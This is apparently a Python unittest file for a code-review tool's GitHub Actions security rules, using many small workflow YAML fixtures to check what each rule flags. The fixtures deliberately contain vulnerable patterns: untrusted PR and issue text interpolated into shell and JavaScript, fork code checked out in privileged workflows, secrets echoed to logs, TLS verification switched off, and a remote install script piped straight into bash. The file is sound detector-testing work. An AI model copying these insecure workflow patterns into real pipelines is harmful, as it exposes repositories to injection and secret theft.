"""GitHub Actions rules added in 0.12."""
import time
import unittest

from agentic_code_review.rules.base import run_rules
from tests.helpers import ids

GHA = {"github-actions"}
WF = ".github/workflows/w.yml"


def found(src, rule_id):
    return [(f.line, f.severity.name, f.detail) for f in run_rules(WF, src, GHA) if f.rule_id == rule_id]


class GithubScriptInjection(unittest.TestCase):
    SRC = ("on: issues\njobs:\n  triage:\n    runs-on: ubuntu-latest\n    steps:\n"
           "      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea # v7.0.1\n"
           "        with:\n          script: |\n            const title = '${{ github.event.issue.title }}'\n"
           "            core.info(title)\n"
           "      - name: label\n        with:\n          script: console.log('${{ github.event.issue.body }}')\n"
           "        uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea # v7.0.1\n")

    def test_untrusted_data_in_a_github_script_is_reported_whatever_the_key_order(self):
        self.assertEqual(found(self.SRC, "ACR-GHA-002"),
                         [(9, "HIGH", "Interpolated into actions/github-script JavaScript."),
                          (13, "HIGH", "Interpolated into actions/github-script JavaScript.")])

    def test_payload_reads_and_script_inputs_of_other_actions_are_quiet(self):
        safe = self.SRC.replace("'${{ github.event.issue.title }}'", "context.payload.issue.title")
        self.assertEqual(found(safe, "ACR-GHA-002"), [(13, "HIGH", "Interpolated into actions/github-script JavaScript.")])
        other = ("on: issues\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n"
                 "      - uses: some/action@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n"
                 "          script: echo '${{ github.event.issue.title }}'\n")
        self.assertNotIn("ACR-GHA-002", ids(WF, other, GHA))


class ManyScripts(unittest.TestCase):
    STEP = "      - uses: actions/github-script@v7\n        with:\n          script: |\n            core.info(`${{ github.event.issue.title }}`)\n"

    def test_thousands_of_lines_called_script(self):
        for body in ("    script: make\n" * 20_000, "      - name: a\n" + "        script: make\n" * 15_000):
            src = "on: issues\njobs:\n  a:\n    runs-on: ubuntu-latest\n" + body + "    steps:\n" + self.STEP
            start = time.perf_counter()
            self.assertEqual([line for line, *_ in found(src, "ACR-GHA-002")], [src.count("\n")])
            self.assertLess(time.perf_counter() - start, 10)                          # took 33 and 64 seconds


class RunMappingsAreNotScripts(unittest.TestCase):
    def test_a_job_named_run_and_defaults_run_do_not_make_env_values_scripts(self):
        src = ("on:\n  issue_comment:\n    types: [created]\ndefaults:\n  run:\n    shell: bash\njobs:\n  run:\n"
               "    runs-on: ubuntu-latest\n    if: startsWith(github.event.comment.body, '/cvt')\n    steps:\n"
               "      - env:\n          BODY: ${{ github.event.comment.body }}\n        run: |\n"
               "          printf '%s' \"$BODY\"\n          echo ${{ github.event.comment.body }}\n")
        self.assertEqual([line for line, *_ in found(src, "ACR-GHA-002")], [16])

    def test_block_scalars_with_chomping_and_plain_multiline_scripts_still_count(self):
        for head in ("run: |+", "run: >-", "run: |2", "run:"):
            src = ("on: issues\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n"
                   f"      - {head}\n          echo ${{{{ github.event.issue.title }}}}\n")
            self.assertEqual([line for line, *_ in found(src, "ACR-GHA-002")], [7], head)


class ExpressionsThatPrintUntrustedText(unittest.TestCase):
    """What counts is what ${{ }} prints: the text itself, however it is reached, not a true or false about it."""

    def found(self, expression):
        src = f"on: issues\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo ${{{{ {expression} }}}}\n"
        return found(src, "ACR-GHA-002")

    def test_the_text_inside_a_function_or_after_a_condition(self):
        for expression in ("toJSON(github.event.issue.title)", "format('{0}!', github.event.comment.body)",
                           "join(github.event.pull_request.labels.*.name, ',')", "github.head_ref || github.ref_name",
                           "github.event_name == 'pull_request' && github.head_ref || github.ref_name",
                           "(startsWith(github.ref, 'refs/') && github.head_ref) || 'main'"):
            self.assertEqual(len(self.found(expression)), 1, expression)

    def test_a_field_named_in_brackets(self):
        for expression in ("github.event.issue['title']", "github['event']['issue']['title']", "github['head_ref']",
                           "github.event['pull_request'].head['ref']", "toJSON(github.event['comment']['body'])"):
            self.assertEqual(len(self.found(expression)), 1, expression)
        for expression in ("github.event.issue['number']", "github['event']['issue']['title'] == 'x'", "matrix.os['title']",
                           "github.event['pull_request']['base']['ref']"):
            self.assertEqual(self.found(expression), [], expression)

    def test_the_whole_event_holds_the_text_too(self):
        for expression in ("toJSON(github.event)", "toJson( github )", "toJSON(github.event.issue)", "toJSON(github.event.pull_request)",
                           "toJSON(github['event'])"):
            self.assertEqual(len(self.found(expression)), 1, expression)
        for expression in ("toJSON(github.event.issue.number)", "toJSON(github.event.inputs)", "toJSON(github.repository)", "toJSON(matrix)",
                           "contains(toJSON(github.event), 'x')", "toJSON(github.event) != '{}'"):
            self.assertEqual(self.found(expression), [], expression)

    def test_a_comparison_or_a_check_prints_true_or_false(self):
        for expression in ("github.event.issue.title == 'x'", "'x' != github.event.issue.title", "github.head_ref == github.ref_name",
                           "contains(github.event.issue.title, 'x')", "startsWith(toJSON(github.event.comment.body), '/run')",
                           "github.head_ref == 'main' && 'prod' || 'dev'", "github.head_ref && 'pr' || 'push'", "!github.head_ref",
                           "github.event.pull_request.base.ref", "'github.event.issue.title'"):
            self.assertEqual(self.found(expression), [], expression)

    def test_an_expression_thousands_of_characters_long(self):
        start = time.perf_counter()
        self.assertEqual(len(self.found("(" * 9000 + "github.head_ref" + ")" * 9000)), 1)
        self.found("github." + "a." * 9000)
        self.assertLess(time.perf_counter() - start, 1)


class WhereAScriptEnds(unittest.TestCase):
    TITLE = "${{ github.event.issue.title }}"

    def lines(self, steps):
        return [line for line, *_ in found("on: issues\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n" + steps, "ACR-GHA-002")]

    def test_env_after_the_script_of_a_widely_indented_step_is_not_the_script(self):
        step = ("      -   run: |\n            echo \"$TITLE\"\n          env:\n            TITLE: {0}\n"
                "      -   run: |\n            echo {0}\n").format(self.TITLE)
        self.assertEqual(self.lines(step), [11])

    def test_a_script_that_writes_a_file_with_run_in_it_goes_on_to_its_own_end(self):
        step = ("      - run: |\n          cat > w.yml <<EOF\n          steps:\n            - run: echo hi\n          EOF\n"
                "          echo {0}\n        env:\n          TITLE: {0}\n").format(self.TITLE)
        self.assertEqual(self.lines(step), [11])

    def test_a_script_begun_on_the_line_of_run_goes_on_below_it(self):
        for first in ("echo hi &&", "\"echo hi;"):
            step = f"      - run: {first}\n          echo {self.TITLE}\n        env:\n          TITLE: {self.TITLE}\n"
            self.assertEqual(self.lines(step), [7], first)


class PermissionForms(unittest.TestCase):
    """permissions: written on one line or with its values in quotes, for ACR-GHA-004 and ACR-GHA-007."""

    def found(self, permissions, rule_id):
        return [(line, severity) for line, severity, _ in found(
            f"on: push\n{permissions}\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: make\n", rule_id)]

    def test_write_all_in_quotes(self):
        for value in ("write-all", '"write-all"', "'write-all'  # for now"):
            self.assertEqual(self.found(f"permissions: {value}", "ACR-GHA-004"), [(2, "MEDIUM")], value)
            self.assertEqual(self.found(f"permissions: {value}", "ACR-GHA-007"), [], value)

    def test_the_oidc_token_on_the_line_of_permissions_or_in_quotes(self):
        for permissions, line in (("permissions: {id-token: write}", 2), ("permissions: { contents: read, 'id-token': \"write\" }", 2),
                                  ("permissions:\n  id-token: 'write'", 3), ("permissions: {\n  id-token: write }", 3),
                                  ("permissions:\n# for the deploy\n  id-token: write", 4)):
            self.assertEqual(self.found(permissions, "ACR-GHA-007"), [(line, "MEDIUM")], permissions)
            self.assertEqual(self.found(permissions, "ACR-GHA-004"), [], permissions)

    def test_a_token_not_granted_is_quiet(self):
        for permissions in ("permissions: {contents: read, id-token: none}", "permissions: {contents: read}  # no id-token: write here",
                            "permissions: read-all  # was write-all", "permissions:\n  contents: read  # id-token: write is the deploy job's"):
            self.assertEqual(self.found(permissions, "ACR-GHA-007") + self.found(permissions, "ACR-GHA-004"), [], permissions)


class SelfHostedRunnerForms(unittest.TestCase):
    def lines(self, runs_on):
        return [line for line, *_ in found("on: pull_request\npermissions: {}\njobs:\n  a:\n    runs-on:" + runs_on
                                           + "\n    steps:\n      - run: echo self-hosted\n", "ACR-GHA-009")]

    def test_each_way_of_naming_the_labels(self):
        for runs_on, line in ((" self-hosted", 5), (" [self-hosted, gpu]", 5), (" {group: x, labels: [self-hosted]}", 5),
                              ("\n      group: x\n      labels: [self-hosted, linux]", 7), ("\n      labels: self-hosted", 6),
                              ("\n      labels:\n        - linux\n        - self-hosted", 8), (" [\n      self-hosted, linux]", 6),
                              ("\n      # the GPU machine\n      - self-hosted", 7), ("\n    - 'self-hosted'", 6)):
            self.assertEqual(self.lines(runs_on), [line], runs_on)

    def test_a_comment_that_names_it_is_not_a_label(self):
        for runs_on in (" ubuntu-latest # not self-hosted", "\n      # self-hosted was too slow\n      - ubuntu-latest",
                        "\n      group: large\n    name: self-hosted tests"):
            self.assertEqual(self.lines(runs_on), [], runs_on)


class EnvironmentFileWrites(unittest.TestCase):
    def lines(self, run):
        src = ("on: pull_request_target\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - env:\n"
               f"          TITLE: ${{{{ github.event.pull_request.title }}}}\n        run: {run}\n")
        return [line for line, *_ in found(src, "ACR-GHA-015")]

    def test_thousands_of_untrusted_names_in_one_file(self):
        steps = "".join(f"      - run: echo $B{n} >> $GITHUB_ENV\n        env:\n          A{n}: ${{{{ github.head_ref }}}}\n" for n in range(1500))
        src = "on: pull_request_target\njobs:\n  a:\n    steps:\n" + steps + "      - run: echo \"x=${A7}\" >> $GITHUB_ENV\n      - run: echo $A7B >> $GITHUB_ENV\n"
        start = time.perf_counter()
        self.assertEqual([line for line, *_ in found(src, "ACR-GHA-015")], [4505])
        self.assertLess(time.perf_counter() - start, 8)                           # took 18 seconds

    def test_each_way_of_writing_the_file(self):
        for run in ('echo "T=$TITLE" >> "$GITHUB_ENV"', 'echo "T=$TITLE" | tee -a "$GITHUB_ENV"', "echo T=$TITLE | tee --append $GITHUB_ENV",
                    "echo $TITLE | tee $GITHUB_PATH", 'echo "T=$TITLE" >> ${{ github.env }}', 'echo "$TITLE" >> "${{ github.path }}"'):
            self.assertEqual(self.lines(run), [8], run)

    def test_reading_the_file_or_writing_another_is_quiet(self):
        for run in ('echo "$TITLE" | tee -a "$GITHUB_STEP_SUMMARY"', 'cat "$GITHUB_ENV"; echo "$TITLE"', 'echo "$TITLE" >> title.txt',
                    'echo "T=ok" | tee -a "$GITHUB_ENV"'):
            self.assertEqual(self.lines(run), [], run)


class MovingGitInstall(unittest.TestCase):
    SHA = "60a0d83039c74a4aee543508d2ffcb1c3799cdea"

    def lines(self, script):
        body = "".join(f"          {line}\n" for line in script.split("\n"))
        return [line for line, *_ in found("on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: |\n" + body,
                                           "ACR-GHA-016")]

    def test_an_install_written_over_several_lines(self):
        self.assertEqual(self.lines(f"pip install --no-cache-dir \\\n  git+https://github.com/o/a@{self.SHA} \\\n  git+https://github.com/o/r@main\npytest"), [9])
        self.assertEqual(self.lines("cargo install \\\n  --git https://github.com/o/r \\\n  --locked"), [8])
        self.assertEqual(self.lines(f"pip install \\\n  git+https://github.com/o/r@{self.SHA}\necho git+https://github.com/o/r"), [])

    def test_pip_named_after_its_python(self):
        self.assertEqual(self.lines("pip3.12 install git+https://github.com/o/r@main"), [7])
        self.assertEqual(self.lines(f"pip3.12 install git+https://github.com/o/r@{self.SHA}"), [])

    def test_cargos_rev_counts_wherever_it_is(self):
        for script in (f"cargo install --rev {self.SHA} --git https://github.com/o/r", f"cargo install --git https://github.com/o/r --rev={self.SHA}",
                       f"cargo install --git https://github.com/o/r \\\n  --rev {self.SHA} tool"):
            self.assertEqual(self.lines(script), [], script)
        for script in ("cargo install --git https://github.com/o/r --branch main", "cargo install --rev main --git https://github.com/o/r"):
            self.assertEqual(self.lines(script), [7], script)


class SecretsInheritedAboveUses(unittest.TestCase):
    def test_the_called_workflow_may_be_named_after_the_secrets(self):
        src = ("on: push\njobs:\n  local:\n    secrets: inherit\n    uses: ./.github/workflows/build.yml\n  release:\n    secrets: inherit\n"
               "    # shared by every repository\n    with:\n      env: prod\n    uses: other-org/ci/.github/workflows/release.yml@v1\n")
        self.assertEqual(found(src, "ACR-GHA-008"),
                         [(7, "MEDIUM", "'other-org/ci/.github/workflows/release.yml@v1' receives every secret in this repository.")])

    def test_inherit_in_quotes_is_the_same_word(self):
        src = "on: push\njobs:\n  release:\n    uses: other-org/ci/.github/workflows/release.yml@v1\n    secrets: %s\n"
        for value in ("'inherit'", '"inherit"', "inherit", "'inherit'  # all of them"):
            self.assertEqual([line for line, *_ in found(src % value, "ACR-GHA-008")], [5], value)
        self.assertEqual(found(src % "inherited", "ACR-GHA-008"), [])


class ActorBotCheck(unittest.TestCase):
    def wf(self, trigger, cond):
        return (f"on:\n  {trigger}:\n    types: [opened, synchronize]\njobs:\n  automerge:\n    runs-on: ubuntu-latest\n"
                f"    if: {cond}\n    steps:\n      - run: gh pr merge --auto --squash \"$PR\"\n")

    def test_actor_or_triggering_actor_compared_with_a_bot_in_a_privileged_workflow(self):
        for trigger in ("pull_request_target", "workflow_run"):
            for cond in ("github.actor == 'dependabot[bot]'", "${{ github.triggering_actor == \"renovate[bot]\" }}",
                         "'dependabot[bot]' == github.actor && true"):
                self.assertEqual([line for line, *_ in found(self.wf(trigger, cond), "ACR-GHA-019")], [7], (trigger, cond))

    def test_the_pull_request_author_or_an_unprivileged_trigger_is_quiet(self):
        self.assertEqual(found(self.wf("pull_request_target", "github.event.pull_request.user.login == 'dependabot[bot]'"),
                               "ACR-GHA-019"), [])
        self.assertEqual(found(self.wf("pull_request", "github.actor == 'dependabot[bot]'"), "ACR-GHA-019"), [])
        self.assertEqual(found(self.wf("pull_request_target", "github.actor != 'dependabot[bot]'"), "ACR-GHA-019"), [])


class SetupGoPinnedToACommit(unittest.TestCase):
    """A commit sha says nothing about the version: its first characters were read as one, so 41dfa... was "v41" and
    reported while 0aacc... and d35c5..., the same action a release apart, were "v0" and no version at all."""
    WF = "on:\n  release:\n    types: [published]\npermissions:\n  contents: write\njobs:\n  publish:\n    runs-on: ubuntu-latest\n    steps:\n"

    def reported(self, step):
        return [line for line, *_ in found(self.WF + step, "ACR-GHA-020")]

    def test_the_version_is_read_from_the_comment_beside_the_sha(self):
        for sha in ("41dfa10bad2bb2ae585af6ee5bb4d7d973ad74ed", "0aaccfd150d50ccaeb58ebd88d36e91967a5f35b", "d35c59abb061a4a6fb18e82ac0862c26744d6ab5"):
            self.assertEqual(self.reported(f"      - uses: actions/setup-go@{sha} # v5.1.0\n"), [10], sha)
            self.assertEqual(self.reported(f"      - uses: actions/setup-go@{sha} # v3.5.0\n"), [], sha)       # before the default cache
            self.assertEqual(self.reported(f"      - uses: actions/setup-go@{sha} # v5.1.0\n        with:\n          cache: false\n"), [], sha)

    def test_a_sha_with_no_comment_is_taken_for_a_current_release(self):
        for sha in ("41dfa10bad2bb2ae585af6ee5bb4d7d973ad74ed", "0aaccfd150d50ccaeb58ebd88d36e91967a5f35b", "d35c59abb061a4a6fb18e82ac0862c26744d6ab5"):
            self.assertEqual(self.reported(f"      - uses: actions/setup-go@{sha}\n"), [10], sha)
        self.assertEqual(self.reported("      - uses: actions/setup-go@v5\n"), [10])
        self.assertEqual(self.reported("      - uses: actions/setup-go@v3\n"), [])


class ReleaseCache(unittest.TestCase):
    def wf(self, on, steps, perms="    permissions:\n      contents: write\n"):
        return f"on:\n{on}jobs:\n  publish:\n    runs-on: ubuntu-latest\n{perms}    steps:\n" + steps

    def test_caches_restored_by_a_release_or_tag_workflow(self):
        steps = ("      - uses: actions/setup-go@40f1582b2485089dde7abd97c1529aa768e1baff # v5.6.0\n"
                 "      - uses: actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020 # v4.4.0\n"
                 "        with:\n          cache: npm\n"
                 "      - uses: actions/cache@0057852bfaa89a56745cba8c7296529d2fc39830 # v4.3.0\n"
                 "        with:\n          path: ~/.m2\n          key: m2\n")
        got = found(self.wf("  push:\n    tags: ['v*']\n", steps), "ACR-GHA-020")
        self.assertEqual([(line, detail) for line, _, detail in got], [
            (10, "The workflow runs on a pushed tag and restores actions/setup-go (caches by default since v4)."),
            (11, "The workflow runs on a pushed tag and restores actions/setup-node cache: npm."),
            (14, "The workflow runs on a pushed tag and restores actions/cache.")])
        secret = steps + "      - run: twine upload dist/*\n        env:\n          TWINE_PASSWORD: ${{ secrets.PYPI_TOKEN }}\n"
        self.assertEqual(len(found(self.wf("  push:\n    tags: ['v*']\n", secret, perms=""), "ACR-GHA-020")), 3)
        uv = "      - uses: astral-sh/setup-uv@v6\n        with:\n          enable-cache: true\n"
        self.assertEqual(len(found(self.wf("  release:\n    types: [published]\n", uv), "ACR-GHA-020")), 1)

    def test_builds_without_cache_and_non_release_workflows_are_quiet(self):
        steps = ("      - uses: actions/setup-go@40f1582b2485089dde7abd97c1529aa768e1baff # v5.6.0\n"
                 "        with:\n          cache: false\n"
                 "      - uses: actions/setup-python@a26af69be951a213d495a4c3e4e4022e16d87065 # v5.6.0\n"
                 "      - uses: actions/setup-go@v3\n      - uses: actions/cache/save@v4\n")
        self.assertEqual(found(self.wf("  push:\n    tags: ['v*']\n", steps), "ACR-GHA-020"), [])
        cached = "      - uses: actions/cache@v4\n        with:\n          path: x\n          key: k\n"
        self.assertEqual(found(self.wf("  push:\n    branches: [main]\n", cached), "ACR-GHA-020"), [])
        self.assertEqual(found(self.wf("  pull_request:\n", cached), "ACR-GHA-020"), [])
        # a tag-triggered check with a read-only token and no secrets publishes nothing
        self.assertEqual(found(self.wf("  push:\n    tags: ['v*']\n", cached, perms="    permissions:\n      contents: read\n"),
                               "ACR-GHA-020"), [])


class WorkflowVerificationOff(unittest.TestCase):
    def wf(self, body):
        return "on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n" + body

    def test_each_switch_is_reported(self):
        for body in ("      - run: curl -fsSLk https://get.example.com/x.sh -o x.sh\n",
                     "      - run: wget --no-check-certificate https://x/y.tgz\n",
                     "      - run: pip install --trusted-host pypi.internal foo==1.0\n",
                     "      - run: git -c http.sslVerify=false clone https://x/y\n",
                     "      - env:\n          NODE_TLS_REJECT_UNAUTHORIZED: '0'\n        run: npm ci\n",
                     "      - run: kubectl --insecure-skip-tls-verify apply -f k8s/\n",
                     "      - run: npm config set strict-ssl false\n"):
            self.assertIn("ACR-GHA-021", ids(WF, self.wf(body), GHA), body)

    def test_verified_downloads_comments_and_explicit_true_settings_are_quiet(self):
        body = ("      # curl -k was needed before the CA was added\n"
                "      - run: curl -fsSL --cacert ca.pem https://x/y -o y\n"
                "      - env:\n          NODE_TLS_REJECT_UNAUTHORIZED: '1'\n        run: kubectl --insecure-skip-tls-verify=false get ns\n")
        self.assertNotIn("ACR-GHA-021", ids(WF, self.wf(body), GHA))


class WorkflowRunArtifact(unittest.TestCase):
    HEAD = ("on:\n  workflow_run:\n    workflows: [ci]\n    types: [completed]\njobs:\n  comment:\n"
            "    runs-on: ubuntu-latest\n    permissions:\n      pull-requests: write\n    steps:\n"
            "      - uses: actions/checkout@08eba0b27e820071cde6df949e0beb9ba4906955 # v4.3.0\n")

    def test_downloads_of_the_triggering_run_into_the_workspace(self):
        src = self.HEAD + (
            "      - uses: actions/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093 # v4.3.0\n"
            "        with:\n          run-id: ${{ github.event.workflow_run.id }}\n          github-token: ${{ github.token }}\n"
            "      - uses: dawidd6/action-download-artifact@ac66b43f0e6a346234dd65d4d0c8fbb31cb316e5 # v11\n"
            "        with:\n          path: ./\n"
            "      - run: |\n          gh run download \"$RUN\" -n coverage\n          bash ./ci/post-comment.sh\n")
        self.assertEqual([(line, detail) for line, _, detail in found(src, "ACR-GHA-022")], [
            (12, "actions/download-artifact unpacks over the checkout."),
            (16, "dawidd6/action-download-artifact unpacks over the checkout."),
            (20, "gh run download unpacks over the checkout.")])

    def test_downloads_into_runner_temp_same_run_downloads_and_other_triggers_are_quiet(self):
        src = self.HEAD + (
            "      - uses: actions/download-artifact@v4\n        with:\n          run-id: ${{ github.event.workflow_run.id }}\n"
            "          path: ${{ runner.temp }}/artifact\n"
            "      - uses: actions/download-artifact@v4\n        with:\n          name: built-here\n"
            "      - uses: actions/download-artifact@v4\n        with:\n          run-id: ${{ github.event.workflow_run.id }}\n"
            "          path: pr-comment\n"
            "      - run: |\n          gh run download \"$RUN\" \\\n            -n coverage \\\n            -D \"$RUNNER_TEMP/cov\"\n")
        self.assertEqual(found(src, "ACR-GHA-022"), [])
        no_checkout = src.replace("      - uses: actions/checkout@08eba0b27e820071cde6df949e0beb9ba4906955 # v4.3.0\n", "")
        self.assertEqual(found(no_checkout.replace("path: pr-comment", "path: ."), "ACR-GHA-022"), [])
        pushed = src.replace("  workflow_run:\n    workflows: [ci]\n    types: [completed]\n", "  push:\n")
        self.assertEqual(found(pushed.replace("path: pr-comment", "path: ."), "ACR-GHA-022"), [])


class PrivilegedCheckoutForms(unittest.TestCase):
    def wf(self, with_):
        return ("on:\n  pull_request_target:\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n"
                "      - uses: actions/checkout@08eba0b27e820071cde6df949e0beb9ba4906955 # v4.3.0\n        with:\n" + with_ +
                "      - run: npm ci && npm test\n")

    def test_merge_commit_and_fork_repository_checkouts_are_reported(self):
        for with_ in ("          ref: ${{ github.event.pull_request.merge_commit_sha }}\n",
                      "          repository: ${{ github.event.pull_request.head.repo.full_name }}\n"):
            self.assertEqual([line for line, *_ in found(self.wf(with_), "ACR-GHA-001")], [9], with_)

    def test_the_base_repository_and_base_sha_are_quiet(self):
        for with_ in ("          ref: ${{ github.event.pull_request.base.sha }}\n",
                      "          repository: ${{ github.repository }}\n"):
            self.assertEqual(found(self.wf(with_), "ACR-GHA-001"), [], with_)

    def test_a_checkout_naming_both_fork_and_head_is_one_finding(self):
        with_ = ("          repository: ${{ github.event.pull_request.head.repo.full_name }}\n"
                 "          ref: ${{ github.event.pull_request.head.sha }}\n")
        self.assertEqual([line for line, *_ in found(self.wf(with_), "ACR-GHA-001")], [10])


class PrivilegedCheckoutInAScript(unittest.TestCase):
    """The PR's code gets into the workspace through a command as well as through actions/checkout."""

    def lines(self, command, on="issue_comment"):
        return [line for line, *_ in found(f"on: [{on}]\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: |\n"
                                           f"          set -e\n          {command}\n          npm ci\n", "ACR-GHA-001")]

    def test_a_command_that_puts_the_pull_requests_code_in_the_workspace(self):
        for command in ("gh pr checkout ${{ github.event.issue.number }}", "cd src && gh pr checkout \"$PR\"", "if ! gh pr checkout $PR; then exit 1; fi",
                        "git checkout ${{ github.event.pull_request.head.sha }}", "git fetch origin && git checkout -q \"${{ github.head_ref }}\"",
                        "git reset --hard ${{ github.event.workflow_run.head_sha }}", "git checkout -b work origin/${{ github.head_ref }}",
                        "git merge ${{ github.event.pull_request.head.sha }}"):
            self.assertEqual(self.lines(command), [8], command)
        self.assertEqual(self.lines("gh pr checkout 12", "pull_request"), [])

    def test_other_commands_and_other_refs(self):
        for command in ("echo \"use gh pr checkout 12 to try it\"", "# gh pr checkout $PR", "gh pr diff $PR", "git checkout ${{ github.event.pull_request.base.sha }}",
                        "git checkout -b ${{ github.head_ref }}", "git diff origin/main ${{ github.event.pull_request.head.sha }}", "git checkout main",
                        "gh pr checkout $PR  # acr:ignore[ACR-GHA-001]"):
            self.assertEqual(self.lines(command), [], command)


class PrivilegedCheckoutOnACondition(unittest.TestCase):
    """ref: with the PR's code behind a condition or built by format() checks out the same code."""

    def lines(self, ref):
        return [line for line, *_ in found("on: [push, pull_request_target]\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n"
                                           f"      - uses: actions/checkout@v4\n        with:\n          ref: {ref}\n", "ACR-GHA-001")]

    def test_the_pull_requests_code_after_a_condition_or_from_format(self):
        for ref in ("${{ github.event_name == 'pull_request_target' && github.event.pull_request.head.sha || github.sha }}",
                    "${{ inputs.ref || github.event.pull_request.head.sha }}", "${{ github.event.pull_request.head.sha || github.sha }}",
                    "${{ format('refs/pull/{0}/merge', github.event.pull_request.number) }}"):
            self.assertEqual(self.lines(ref), [8], ref)

    def test_another_ref_or_a_condition_that_leaves_forks_out_is_quiet(self):
        for ref in ("${{ github.event.pull_request.head.sha != '' && github.event.pull_request.base.sha || github.sha }}",
                    "${{ github.event_name == 'pull_request' && github.event.pull_request.head.sha || github.sha }}",
                    "${{ github.event.pull_request.head.repo.full_name == github.repository && github.head_ref || github.ref }}",
                    "${{ format('refs/heads/{0}', github.event.repository.default_branch) }}"):
            self.assertEqual(self.lines(ref), [], ref)


class WorkflowRunInjection(unittest.TestCase):
    def wf(self, expr):
        return ("on:\n  workflow_run:\n    workflows: [ci]\n    types: [completed]\njobs:\n  report:\n    runs-on: ubuntu-24.04\n"
                f"    steps:\n      - run: echo \"${{{{ {expr} }}}}\"\n")

    def test_what_a_fork_chooses_is_untrusted(self):
        for expr in ("github.event.workflow_run.head_branch", "github.event.workflow_run.head_commit.message",
                     "github.event.workflow_run.display_title", "github.event.pull_request.head.repo.default_branch",
                     "github.event.pages[0].page_name"):
            self.assertIn("ACR-GHA-002", ids(".github/workflows/r.yml", self.wf(expr), {"github-actions"}), expr)

    def test_ids_and_shas_are_not(self):
        for expr in ("github.event.workflow_run.head_sha", "github.event.workflow_run.id", "github.event.workflow_run.conclusion"):
            self.assertNotIn("ACR-GHA-002", ids(".github/workflows/r.yml", self.wf(expr), {"github-actions"}), expr)


class PinnedActions(unittest.TestCase):
    def test_a_digest_pinned_container_step_and_a_commented_out_step_are_quiet(self):
        wf = ("permissions: {}\non: push\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n"
              "      # - uses: org/old@v1  (replaced below)\n"
              "      - uses: docker://alpine:3.20@sha256:" + "a" * 64 + "\n"
              "      - uses: org/act@" + "b" * 40 + " # v1\n")
        self.assertEqual(ids(".github/workflows/x.yml", wf, {"github-actions"}), [])

    def test_a_tag_is_still_reported(self):
        wf = "permissions: {}\non: push\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n      - uses: org/act@v1\n"
        self.assertEqual(ids(".github/workflows/x.yml", wf, {"github-actions"}), ["ACR-GHA-003"])


class SecretPrinted(unittest.TestCase):
    def wf(self, cmd):
        return f"permissions: {{}}\non: push\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: {cmd}\n"

    def test_a_secret_that_reaches_the_log_is_reported(self):
        for cmd in ("echo ${{ secrets.DEPLOY_KEY }}", "echo \"key=${{ secrets.KEY }}\" | tee key.txt",
                    "printf '%s' \"${{ secrets.KEY }}\" >&2", "echo ${{ secrets.KEY }} || true"):
            self.assertIn("ACR-GHA-005", ids(".github/workflows/x.yml", self.wf(cmd), {"github-actions"}), cmd)

    def test_a_secret_written_to_a_file_or_piped_into_a_command_is_not(self):
        for cmd in ("echo \"${{ secrets.KUBECONFIG }}\" | base64 -d > ~/.kube/config",
                    "printf '%s' \"${{ secrets.SSH_KEY }}\" > ~/.ssh/id_ed25519",
                    "echo ${{ secrets.REGISTRY_TOKEN }} | docker login ghcr.io -u bot --password-stdin",
                    "echo \"::add-mask::${{ secrets.DERIVED }}\""):
            self.assertNotIn("ACR-GHA-005", ids(".github/workflows/x.yml", self.wf(cmd), {"github-actions"}), cmd)


    def test_only_what_the_printing_command_is_given_is_printed(self):
        for cmd in ("echo deploying && curl -H \"X-Key: ${{ secrets.API_KEY }}\" https://api.corp",
                    "echo start; ./deploy.sh --token ${{ secrets.DEPLOY }}", "echo y | helm registry login -p ${{ secrets.PASS }} corp",
                    "cat > ~/.kube/config <<< \"${{ secrets.KUBECONFIG }}\"", "cat <<< '${{ secrets.KEY }}' > key.pem"):
            self.assertNotIn("ACR-GHA-005", ids(".github/workflows/x.yml", self.wf(cmd), {"github-actions"}), cmd)
        for cmd in ("make && echo ${{ secrets.TOKEN }}", "echo 'a; b' ${{ secrets.TOKEN }}", "echo \"> ${{ secrets.TOKEN }}\"",
                    "echo ${{ inputs.x || 'y' }} ${{ secrets.TOKEN }}", "echo ${{ secrets.TOKEN }} && make > log",
                    "\"echo ${{ secrets.TOKEN }}\"", "bash -c 'echo ${{ secrets.TOKEN }}'"):
            self.assertIn("ACR-GHA-005", ids(".github/workflows/x.yml", self.wf(cmd), {"github-actions"}), cmd)


class SecretNamedInBrackets(unittest.TestCase):
    def found(self, cmd):
        return [line for line, *_ in found(f"permissions: {{}}\non: push\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: {cmd}\n",
                                           "ACR-GHA-005")]

    def test_a_secret_named_in_brackets_is_a_secret(self):
        self.assertEqual(self.found("echo ${{ secrets['DEPLOY_KEY'] }}"), [7])
        self.assertEqual(self.found("make && echo \"${{ secrets['KEY'] }}\" | tee key.txt"), [7])

    def test_the_same_exceptions_hold(self):
        for cmd in ("echo ${{ secrets['GITHUB_TOKEN'] }}", "echo ${{ secrets['KEY'] }} | base64 -d > key.pem",
                    "echo start; ./deploy.sh ${{ secrets['KEY'] }}"):
            self.assertEqual(self.found(cmd), [], cmd)


class RemoteScriptOverLines(unittest.TestCase):
    def test_a_download_piped_to_a_shell_on_the_next_line_is_reported_once(self):
        wf = ("permissions: {}\non: push\njobs:\n  b:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: |\n"
              "          curl -fsSL https://get.example.com/install.sh \\\n            | bash -s -- --yes\n          make\n")
